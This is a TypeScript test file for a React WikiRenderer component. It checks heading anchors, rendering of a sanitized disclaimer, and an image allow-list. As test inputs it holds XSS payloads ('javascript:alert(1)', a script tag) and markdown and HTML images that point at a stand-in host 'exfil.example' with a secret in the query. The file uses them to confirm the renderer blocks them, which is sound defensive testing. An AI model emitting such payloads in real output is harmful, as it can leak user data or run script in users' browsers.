import { DISCLAIMER, parseSections, WIKI_DISCLAIMER } from '@legaltl/shared';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { WikiRenderer } from './WikiRenderer';

/** Ids of the rendered H2 elements, in order. */
function renderedH2Ids(markdown: string, disclaimerMd: string | null = WIKI_DISCLAIMER): string[] {
  const html = renderToStaticMarkup(
    <WikiRenderer disclaimerMd={disclaimerMd} markdown={markdown} />,
  );
  return [...html.matchAll(/<h2 id="([^"]*)"/g)].map((m) => m[1]!);
}

// §7.2: the anchors the matcher returns (parseSections) must equal the ids the renderer assigns.
const BODIES: Record<string, string> = {
  plain: '## Severability\n\nText.\n\n## Governing law\n\nText.',
  duplicates: '## Notice\n\n## Notice\n\n## Notice',
  'h1 equal to h2': '# Severability\n\n## Severability',
  'inline html': '## <abbr>NDA</abbr> basics\n\n## NDA basics',
  'html then same text': '## Term <span>one</span>\n\n## Term one',
  'inline code and emphasis': '## The `force majeure` *clause*\n\n## **Bold** _words_',
  links: '## See [section 5](#x) and <https://example.com>',
  accents: '## Résumé clause\n\n## Ünïcödé',
  emoji: '## 🙂 Smile clause',
  punctuation: '## What\'s "in" (and out)?',
  'leading digits': '## 1. Introduction\n\n## 2.1 Scope',
  'image in heading': '## ![logo](x.png) Branding',
  setext: 'Setext heading\n---\n\n## Setext heading',
  'user-content prefix': '## user-content-x',
  'heading equal to disclaimer': `## ${WIKI_DISCLAIMER}`,
  'raw html block': '<h2>Raw</h2>\n\n## Raw',
};

describe('WikiRenderer heading ids match parseSections anchors', () => {
  it.each(Object.entries(BODIES))('%s', (_name, body) => {
    expect(renderedH2Ids(body)).toEqual(parseSections(body).map((s) => s.anchor));
  });

  it('gives headings in an admin-edited disclaimer no ids, so they cannot clash', () => {
    const body = '## Notice\n\nText.';
    expect(renderedH2Ids(body, '## Notice\n\nNot legal advice.')).toEqual(['notice']);
  });
});

describe('WikiRenderer', () => {
  it('shows the disclaimer as a notice, separate from the content', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer disclaimerMd={DISCLAIMER} markdown="Body **text**." />,
    );
    expect(html).toMatch(
      new RegExp(`<div role="note"[^>]*><p>${escape(DISCLAIMER)}</p></div><div[^>]*><p>Body`),
    );
    expect(html).toContain('<strong>text</strong>');
  });

  it('renders the disclaimer as sanitized Markdown, with safe links only', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer
        disclaimerMd={
          'Not **legal advice**. See [terms](https://example.org/terms) and [x](javascript:alert(1)).' +
          '\n\n<script>alert(1)</script>'
        }
        markdown="Body."
        newTabLinks
      />,
    );
    expect(html).toContain('<strong>legal advice</strong>');
    expect(html).toContain(
      '<a href="https://example.org/terms" target="_blank" rel="noopener noreferrer">terms</a>',
    );
    expect(html).not.toContain('javascript:');
    expect(html).not.toContain('<script');
  });

  it('shows no notice when there is no disclaimer', () => {
    const html = renderToStaticMarkup(<WikiRenderer disclaimerMd={null} markdown="Body." />);
    expect(html).not.toContain('role="note"');
  });
});

function escape(text: string): string {
  return text.replace(/[[\]]/g, '\\$&');
}

describe('WikiRenderer images', () => {
  it('loads images only from this site (no third-party requests from model output)', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer
        disclaimerMd={null}
        markdown={[
          '![a](https://exfil.example/a.gif?d=SECRET)',
          '![b](//exfil.example/b.gif)',
          '![c](http:exfil.example/c.gif)',
          '![d](/static/d.png)',
          '![e](e.png)',
          '<img src="https://exfil.example/raw.gif">',
        ].join(' ')}
      />,
    );
    expect(html).not.toContain('exfil.example');
    expect(html).toContain('src="/static/d.png"');
    expect(html).toContain('src="e.png"');
    // Blocked images leave no empty src (React warns about it) and show their description.
    expect(html).not.toContain('src=""');
    expect(html).toContain('[image: a]');
    expect(html.match(/<img/g)).toHaveLength(2);
  });

  it('still drops unsafe link protocols', () => {
    const html = renderToStaticMarkup(
      <WikiRenderer disclaimerMd={null} markdown="[x](javascript:alert(1))" />,
    );
    expect(html).not.toContain('javascript:');
  });
});

describe('numbered sections (§13.3)', () => {
  it('numbers H2s by styling only: heading text and anchors are unchanged', () => {
    const markdown = '## Severability\n\nText.\n\n## Governing law\n\nText.';
    const html = renderToStaticMarkup(<WikiRenderer disclaimerMd={null} markdown={markdown} />);
    expect(html).toContain('<h2 id="severability">Severability</h2>');
    expect(html).toContain('<h2 id="governing-law">Governing law</h2>');
    expect(html).not.toMatch(/\(\d\)/);
    expect(renderedH2Ids(markdown)).toEqual(parseSections(markdown).map((s) => s.anchor));
  });
});
